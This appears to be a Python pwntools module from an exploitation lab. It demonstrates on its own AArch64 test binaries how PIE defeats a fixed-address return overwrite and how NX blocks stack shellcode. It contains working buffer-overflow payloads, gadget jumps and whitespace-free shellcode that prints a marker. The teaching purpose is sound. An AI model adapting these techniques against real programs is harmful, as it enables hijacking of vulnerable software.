"""段階2/3 の対照（PIE・NX が何を止めるか）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから

def run_level2_contrast() -> bool:
    """ASLR が何に効くのかを、PIE の有無だけで切り分ける。

    hello_aarch64 は No PIE なので、ASLR が有効でも .text のアドレスは固定。
    同じペイロードを PIE 版（hello_aarch64_pie）に撃つと、ベースが毎回変わるので届かない。
    """
    fixed = ELF("./hello_aarch64", checksec=False).symbols["gadget_exec_cmd"]
    payload = b"A" * OFFSET + p64(fixed)
    log.info(f"固定アドレス {fixed:#x} を両方に撃つ")

    def shoot(binary, tries=1):
        """固定アドレスを1回撃つ。qemu 越しは遅いので、タイムアウト殺し（-9）はやり直す。"""
        st, out = None, b""
        for _ in range(tries):
            io = process(binary, aslr=True)
            io.sendline(payload)
            io.shutdown("send")
            out = io.recvall(timeout=10).decode(errors="replace")
            st = io.poll()
            io.close()
            if st != -9:            # -9 は pwntools のタイムアウト殺し。判定に使わない
                break
        return st, out

    st, out = shoot("./hello_aarch64")
    ok_no_pie = "PWNED_AARCH64" in out
    log.info(f"no-pie: exit={st} 乗っ取り={'成功' if ok_no_pie else '失敗'}")

    # 固定アドレスは PIE ベースと無関係なので SIGSEGV で死ぬ。qemu 越しの遅さで
    # -9（タイムアウト）になることがあるため、最大3回まで試す。
    st, out = shoot("./hello_aarch64_pie", tries=3)
    ok_pie = st == -11
    log.info(f"pie: exit={st} 乗っ取り={'成功' if 'PWNED_AARCH64' in out else '失敗'}")
    results = {"no-pie": ok_no_pie, "pie": ok_pie}

    log.info("Lv2 対照: ASLR 有効でも No PIE なら固定アドレスで届く。PIE なら届かない")
    return results["no-pie"] and results["pie"]


def run_level3_contrast() -> bool:
    """NX が何を止めるのかを、同じペイロードで切り分ける。

    gadget_jmp_sp（mov x16, sp ; br x16）でスタック上に置いたコードへ飛ばす。
      - hello_aarch64（-z execstack）      : スタックが実行できるので書いたコードが走る
      - hello_aarch64_nx（NX 有効）        : 同じペイロードで SIGSEGV

    アドレスは要らない。main の epilogue 直後の sp は buf+272 なので、272 バイト目から
    シェルコードを置けばそのまま飛べる。
    """
    jmp_sp = ELF("./hello_aarch64", checksec=False).symbols["gadget_jmp_sp"]

    # scanf("%s") を通すため、シェルコードに空白文字（0x09-0x0d, 0x20）を含めない。
    # x0=0 は eor、1 は add、exit(93) は write の x8=64 に 29 を足して作る。
    sc = asm("""
        adr x1, msg
        eor x0, x0, x0
        add x0, x0, #1
        mov x2, #19
        mov x8, #64
        svc #0
        add x8, x8, #29
        eor x0, x0, x0
        svc #0
    msg:
        .ascii "PWNED_STACK_AARCH64"
    """)
    if not clean(sc):
        log.failure("シェルコードに空白バイトが混ざっている")
        return False

    payload = b"A" * 264 + p64(jmp_sp) + sc
    log.info(f"gadget_jmp_sp = {jmp_sp:#x}  shellcode = {len(sc)} バイト")

    results = {}
    for name, binary in (("execstack", "./hello_aarch64"), ("nx", "./hello_aarch64_nx")):
        io = process(binary)
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=4)
        st = io.poll()
        io.close()
        ok = (b"PWNED_STACK_AARCH64" in out) if name == "execstack" else (st == -11)
        log.info(f"{name}: exit={st} マーカー={'あり' if b'PWNED_STACK_AARCH64' in out else 'なし'}")
        results[name] = ok

    log.info("Lv3 対照: execstack は実行できて、NX は SIGSEGV で止める")
    return results["execstack"] and results["nx"]
